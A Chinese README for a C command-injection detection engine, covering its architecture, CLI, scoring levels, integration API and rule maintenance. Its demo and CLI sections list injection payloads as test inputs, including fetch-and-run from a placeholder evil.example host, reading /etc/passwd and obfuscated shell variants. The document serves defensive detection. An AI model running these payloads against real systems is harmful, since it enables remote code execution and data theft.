# cmdi — 高性能命令注入检测引擎（V3.6.0）

`cmdi` 是一个纯 C11 的命令注入检测引擎：输入**单条待检查文本**（参数值、脚本片段或命令串），输出风险分、等级、命中原因与语法诊断位图。

**本仓库只做引擎**：不包含 HTTP 协议解析、WAF 适配层、HTTP 检测服务或压测工具；请求取参、URL/JSON/Unicode 解码、分块/压缩处理等均由调用方（WAF/网关/应用）完成。

## 1. 结论速览（实测）

| 项目 | 结果 |
| :--- | :--- |
| 原始方案对照（292 条语料，阈值 60） | 原文 demo：TPR **40.6%** / FPR **3.3%** / 1 例死循环 → 当前引擎：TPR **100%（170/170）** / FPR **0.0%（0/122）** / 0 死循环 |
| 困难正常样本（90 条：代码/SQL/日志/URL/中文等） | 误报 **0/90（0.0%）**（`corpus/benign_hard.tsv`） |
| 语法/方言对抗（35 条全恶意） | 命中 **35/35（100%）**（保留字/赋值/子壳/ANSI-C 八进制/变量拼接/cmd 方言/`-enc` 载荷解码递归） |
| 内存 / 延迟 | 规则包 `rules/cmdi_rules.blob` **19,088 B（18.64 KiB）**；平均 **~0.45 µs/eval**（`-O2`，混合长度语料，单线程；热路径零 `malloc`、无锁） |
| 健壮性 | ASan/UBSan 全语料 + 30 万随机输入（含规则包加载器随机负向测试）通过；自测 **61 条正例 + 7 条规则包完整性**通过 |
| 可维护性 | 279 个 C 函数，**圈复杂度全部 ≤ 16**（`CC>16` 0 个，均值 6.52，最高 16；lizard 统计 `src demo examples`） |
| **职责边界** | 引擎库 `libcmdi`（parser + engine + classify/decode + ruleset）只做命令串检查，零协议依赖、零 IO、热路径零分配；共享库仅导出 **9 个** `CMDI_API` 符号 |

> 评测为**自建、单标注**语料，用于证明相对原文的修复有效性与缺陷敏感度，不替代上线前用真实流量负样本做的阈值再校准（详见 `AUDIT.md` §3 局限）。

## 2. 分层与目录

| 职责 | 位置 | 说明 |
| :--- | :--- | :--- |
| 公共 API | `include/cmdi.h` | 不透明规则集句柄、加载/求值/信息/释放、状态码、结果结构（含 `syntax` 诊断位图） |
| 文法解析器 | `src/cmdi_parser.c` + `src/cmdi_parser.h` | 手写词法状态机 + 递归下降（`script → list → pipeline → simple`）；只产出语义回调事件，不计分、不感知规则、零 malloc |
| 检测引擎 | `src/cmdi_engine.c` + `src/cmdi_classify.c` + `src/cmdi_decode.c`（私有契约 `src/cmdi_eval.h`） | 求值状态机/评分、词级分类与判据、混淆解码（base64/UTF-16LE/反斜杠转义/元字符扫）；不读文件、不 `malloc` |
| 规则集 | `src/cmdi_ruleset.c` | 二进制规则包（Flat Blob v3）加载、CRC32/布局/内容校验、命令查表；不含检测逻辑 |
| 规则数据 | `rules/rules.yaml` → `rules/cmdi_rules.blob` | 437 条规则，独立于引擎二进制分发，运行期加载 |
| 命令行工具 | `src/cmdi_cli.c` | 独立可执行（仅链接 `libcmdi.a`）；自测/信息/单条/批量/基准/fuzz |
| **演示程序** | `demo/cmdi_demo.c` | 仅依赖公共 API：内置演示用例、交互模式、单条、批量（`make demo`） |
| 最小集成示例 | `examples/quickstart.c` | 约 50 行 C 代码展示“加载 → 求值 → 阈值判定”（`make example`） |
| 评测/工具 | `tools/`、`baseline/`、`corpus/`、`results/` | 规则编译、语料生成、基线对照评测与结果 |

```
cmdi/
├── include/cmdi.h           # 引擎公共 API
├── src/                     # 引擎库源码（parser/engine/classify/decode/ruleset）+ CLI
├── demo/cmdi_demo.c         # 演示程序（make demo）
├── examples/quickstart.c    # 最小集成示例（make example）
├── rules/                   # rules.yaml / cmdi_rules.blob / selftest.tsv / README.md
├── tools/                   # rulec.py、make_corpus.py、eval.py、extract_baseline.py
├── baseline/                # 原文代码（仅用于对照评测）
├── corpus/                  # 标注语料（corpus.tsv / syntax_adv.tsv / benign_hard.tsv）
├── results/                 # report.md / metrics.json / base.tsv / fixed.tsv
├── AUDIT.md ASSESSMENT.md ROADMAP.md
└── Makefile
```

## 3. 快速开始

```bash
make all            # 生成 rules/cmdi_rules.blob + libcmdi.a/.dylib（引擎）+ build/cmdi（CLI）
make demo           # 编译并运行演示程序 demo/cmdi_demo.c（内置 10 条用例）
make test           # rulec --check + CLI --selftest（61+7）+ demo 冒烟
make eval           # 基线对照 + 语法对抗 + 困难正常样本评测，刷新 results/
make example        # 编译并运行最小集成示例 examples/quickstart.c
make asan           # ASan/UBSan：自测 + 全语料 + 30 万 fuzz（含规则包加载器）
make install        # 安装引擎库/共享库/cmdi.h/pkg-config/CLI/规则包（PREFIX 可配）
make clean
```

CLI（`-r` 指定规则包，默认 `$CMDI_RULES_BLOB` 或 `rules/cmdi_rules.blob`）：

```bash
./build/cmdi --version                                # cmdi 3.6.0 (api 4)
./build/cmdi --info                                   # 规则集信息（版本/规则数/槽数/blob 大小/CRC）
./build/cmdi -r rules/cmdi_rules.blob --selftest      # 自测（用例取自 blob 同目录 selftest.tsv）
./build/cmdi -e '127.0.0.1; cat /etc/passwd'          # 单条评估（支持 \n \t \\ 转义）
./build/cmdi -f corpus/corpus.tsv                     # 批量：label tech score level reason cmd
./build/cmdi -b corpus/corpus.tsv 300000              # 延迟基准
./build/cmdi --fuzz 300000                            # 随机输入 + 损坏规则包模糊测试
```

## 4. Demo（`demo/cmdi_demo.c`）

演示程序只使用公共 API（`include/cmdi.h`），默认按 **60 告警 / 100 拦截** 给出 ALLOW/WARN/BLOCK 判定并展示 `level / score / cmd / reason / syntax`；输出为终端着色（非 tty 自动关闭）。

```bash
make demo                                    # 内置 10 条用例（恶意/混淆/正常对照）
./build/cmdi_demo -r rules/cmdi_rules.blob   # 同上
./build/cmdi_demo -r rules/cmdi_rules.blob -i        # 交互模式，每行一条，:q 退出
echo 'curl http://evil.example/x.sh | sh' | ./build/cmdi_demo -i
./build/cmdi_demo -r rules/cmdi_rules.blob -e '127.0.0.1; cat /etc/passwd'
./build/cmdi_demo -r rules/cmdi_rules.blob -f payloads.txt   # 每行一条，# 开头跳过
```

内置用例输出示例：

```
cmdi demo | engine 3.6.0 | api 4 | rules 437 | checksum 0xb50f85a5

[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=- | 127.0.0.1; cat /etc/passwd
[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=ANSI_DECODE | $'\143\141\164' /etc/passwd
[PASS] BLOCK CRITICAL score=165 cmd=sh         reason=ADJACENCY_CHAIN_MATCH        syn=BASE64 | echo aWQ= | base64 -d | sh
[PASS] BLOCK HIGH     score=125 cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=VAR_SPLICE | c${x}at /etc/passwd
[PASS] BLOCK HIGH     score=110 cmd=wget       reason=SEMANTIC_DOWNLOAD_LAND       syn=- | wget http://evil.example/x -O /tmp/x
[PASS] WARN  MEDIUM   score=85  cmd=whoami     reason=CMD_ARG_MATRIX_MATCH         syn=- | whoami
[PASS] WARN  MEDIUM   score=85  cmd=whoami     reason=CMD_ARG_MATRIX_MATCH         syn=- | 127.0.0.1;wh``oami
[PASS] ALLOW LOW      score=45  cmd=cat        reason=CMD_ARG_MATRIX_MATCH         syn=- | sudo cat /etc/hosts
[PASS] ALLOW LOW      score=58  cmd=curl       reason=CMD_ARG_MATRIX_MATCH         syn=- | curl http://cdn.example/logo.png
[PASS] ALLOW LOW      score=33  cmd=python     reason=CMD_ARG_MATRIX_MATCH         syn=- | python -c "print('hello')"

10/10 cases passed | avg ~566 ns/eval
```

## 5. 输出判级

| 等级 | score | 建议动作 |
| :--- | :--- | :--- |
| `NONE` | 0 | 放行 |
| `LOW` | 1–59 | 记录特征，不拦截（`; cat`/`; ls` 等弱信号落在此档） |
| `MEDIUM` | 60–99 | 告警 / 可选拦截（**默认告警阈值**） |
| `HIGH` | 100–149 | 拦截 |
| `CRITICAL` | ≥150，或 ≥100 且带混淆标记 | 拦截 + 重点审计 |

`reason`：`CMD_ARG_MATRIX_MATCH`、`ADJACENCY_CHAIN_MATCH`、`NESTED_SCRIPT_CHAIN`、`NESTED_SCRIPT_DEPTH_LIMIT`、`REDIRECT_SENSITIVE_PATH`、`ESCAPED_OBFUSCATED_UNKNOWN_CMD`、`VARIABLE_COMMAND`、`ENCODED_POWERSHELL_COMMAND`、`DECODED_ENCODED_COMMAND`、`SUBSHELL_DEPTH_OVERFLOW`、`QUOTE_BREAKOUT_CONTEXT`、`CODE_EXEC_SINK`、`UNKNOWN_CMD_SENSITIVE_ARG`、`UNKNOWN_CMD_STANDALONE_ARG`、`UNKNOWN_CMD_SCRIPT_ARG`、`ESCAPE_DECODED_COMMAND`、`HERESTRING_SCRIPT`、`HEREDOC_SCRIPT`、`QUOTED_SHELL_STRING`、`SEMANTIC_DOWNLOAD_LAND`、`SEMANTIC_DOWNLOAD_EXEC_LAND`、`SEMANTIC_DOWNLOAD_SYS_TARGET`、`PIPE_LITERAL_SCRIPT`。

`syntax`（`CMDI_SYN_*`，诊断位图，不直接决定分值）：`KEYWORD`、`ASSIGN`、`ANSI_DECODE`、`VAR_SPLICE`、`VAR_CMD`、`WIN_VAR`、`BASE64`、`DECODE_DEPTH`、`UNKNOWN_CMD`、`ESCAPE_DECODE`、`VAR_EXPAND`、`HEX_DECODE`。

## 6. 集成方式

**边界契约**：`libcmdi` 的输入是**单条待检查文本**（通常由调用方提取并完成归一化解码的参数值/命令串），输出风险分与原因；HTTP 请求解析、取参、URL/JSON/Unicode/压缩解码、业务白名单均属调用方职责。

```c
#include <cmdi.h>   /* 编译链接 build/libcmdi.a 或 -lcmdi */

static cmdi_ruleset_t *g_rs; /* 启动时加载，只读，可跨线程共享 */

int app_init(const char *blob_path) {
    cmdi_status_t st = cmdi_ruleset_load_file(blob_path, &g_rs);
    if (st != CMDI_OK) {
        /* fail-closed：规则包损坏/版本不符时不要带着空规则启动 */
        return -1;
    }
    return 0;
}

int app_check(const char *value, size_t len) {
    cmdi_result_t r;
    cmdi_eval(g_rs, value, len, &r);   /* 零 malloc、无锁，平均 ~0.45 µs */
    if (r.score >= 100) return 2;      /* 拦截 */
    if (r.score >= 60)  return 1;      /* 告警 */
    return 0;
}

void app_fini(void) { cmdi_ruleset_free(g_rs); }
```

完整可运行示例见 `examples/quickstart.c`（`make example`）与 `demo/cmdi_demo.c`（`make demo`）。

```bash
# 方式 A：静态库（最简单，无运行期依赖）
cc -std=c11 -Iinclude examples/quickstart.c build/libcmdi.a -o quickstart
./quickstart rules/cmdi_rules.blob

# 方式 B：安装后使用 pkg-config（make install PREFIX=... 生成 cmdi.pc；macOS 动态库需 rpath）
cc -std=c11 $(pkg-config --cflags cmdi) examples/quickstart.c \
   $(pkg-config --libs cmdi) -Wl,-rpath,$PREFIX/lib -o quickstart
```

- **阈值策略**：引擎只返回 `score` / `level`，不内置放行/拦截动作；调用方按业务风险选定阈值（默认口径 `>=60` 告警、`>=100` 拦截）。
- **线程安全**：规则集加载后只读可跨线程共享；`cmdi_eval` 无全局可变状态、不分配堆内存，可任意并发调用。
- **规则热更新**：加载新 blob 得到新 `cmdi_ruleset_t *`，原子交换指针，旧句柄在所有在途请求结束后 `cmdi_ruleset_free`。
- **规则包拒绝语义**：`CMDI_ERR_SIZE / MAGIC / VERSION / LAYOUT / CHECKSUM / CONTENT` 明确返回，不在损坏包上继续检测。
- **输入约定**：由调用方完成一次归一化解码（URL/表单 `%XX`、`+`→空格 → UTF-8），显式传 `len`，不依赖 `\0` 结尾；建议对超长参数（>8 KB）做上层限制或采样；API 文档示例类字段可按参数名/Content-Type 放行。
- **共享库导出**：仅 `cmdi_version / cmdi_api_version / cmdi_level_name / cmdi_status_str / cmdi_eval / cmdi_ruleset_load_file / cmdi_ruleset_load_memory / cmdi_ruleset_info / cmdi_ruleset_free` 9 个符号。

## 7. 规则维护

```bash
# 1) 编辑 rules/rules.yaml（格式见 rules/README.md）
# 2) 重新编译规则包（校验名称唯一/类别合法/总数=437，自动重算 CRC32）
python3 tools/rulec.py                 # -> rules/cmdi_rules.blob
python3 tools/rulec.py --check         # CI：确认 blob 与 YAML 一致（不一致返回 1）
# 3) 回归
make test && make eval
# 4) 部署仅需分发新的 rules/cmdi_rules.blob（引擎二进制不变）
```

- 规则内容（命令名/基础分/类别/参数权重）在 `rules/rules.yaml`；语法与评分配置在规则包头（`weight_lut`、邻接矩阵、`feat_flags`、`syntax_params`）。
- 增删规则超过 437 条时需同步修改 `tools/rulec.py` 的 `EXPECTED_RULES`（槽数 1024 固定，负载上限 0.7 由编译器校验）；规则包格式变更需同时提升 `FORMAT_VERSION`（`rulec.py`、`cmdi.h`、`cmdi_internal.h` 三处一致）。
- 当前规则包指纹：**437 条 / 19,088 B / `format_version=3` / `checksum=0xb50f85a5` / `sha256=05a1cad7aba9e65b39730c9c0388062c6d25f4c544b0e5dbb573b0e6db2a40d6`**。
- 自测数据在 `rules/selftest.tsv`（`kind=eval|blob`），改完执行 `make test`。

## 8. 已知残余面

V3 已覆盖：八进制 ANSI-C（`$'\143\141\164'`）、变量拼命令名（`c${x}at`）、`-enc` base64/UTF-16LE 载荷解码递归、Windows `%var%`/`%var:~i,j%`/`!var!`/`for /f`/`^` 转义、复合语句保留字（`if/for/while/until/case/function`）、赋值前缀与子壳/管道、未知命令敏感实参、运行期转义与 here-string/heredoc 脚本、变量常量传播、管道字面量解码链（base64/xxd/openssl/printf/内联解释器）。

仍未覆盖：URL/HTML/Unicode 归一化（由调用方完成）、PowerShell 完整语义（插值/调用运算符/子表达式仅按词法与脚本串处理）、参数名与上下文策略、单 Token >511 B 仅保留前缀查表；规则表外命令仅带普通 URL 时不单独计分；`here-doc` 仅处理“重定向目标位于行尾”形态；`printf/echo -e` 反斜杠构造仅解码 `\xHH`、`\NNN`、`\uHHHH(ASCII)`。完整清单与理由见 `AUDIT.md` §5–§6。

## 9. 版本与变更记录

- **V3.6.0（2027-01-01）**：仓库收敛为**只做引擎**——移除 WAF HTTP 适配层（`waf/`、`include/cmdi_http.h`）、检测服务（`service/`）及 HTTP 基准；CLI 移除 `--http`/`--fuzz-http`；新增 `demo/cmdi_demo.c`（`make demo`）；引擎 API/ABI（API 4）与规则包（v3，437 条）不变。
- **V3.5.2（2027-01-01）**：全仓 C 函数圈复杂度治理（405 → 0 个超限，CCN ≤16，均值 6.45）；解析器 `LEX_TBL[256]` 查表分派、公共助手复用；修复查表后未闭合 `!` 死循环。
- **V3.5.1（2027-01-01）**：裸侦察命令（`id`/`whoami`）免独立折扣、`/tmp` 目录落地协同、管道字面量解码链扩展（`xxd -r`/`openssl`/解释器内联 base64/`printf` 格式串）。
- **V3.5.0（2026-12-27）**：流式语义事实层（`CMD_CAPS`/`FACT_*` 协同、栈上变量常量传播、管道字面量传递）。
- **V3.4.x（2026-12-26）**：职责边界收敛、未知命令敏感实参、脚本参数递归、引号逃逸重扫、`CODE_EXEC_SINK`。
- **V3.3 及更早**：文法解析（Stage A）、规则包 v3、基线对照评测（Stage B）、共享库/安装工程化。
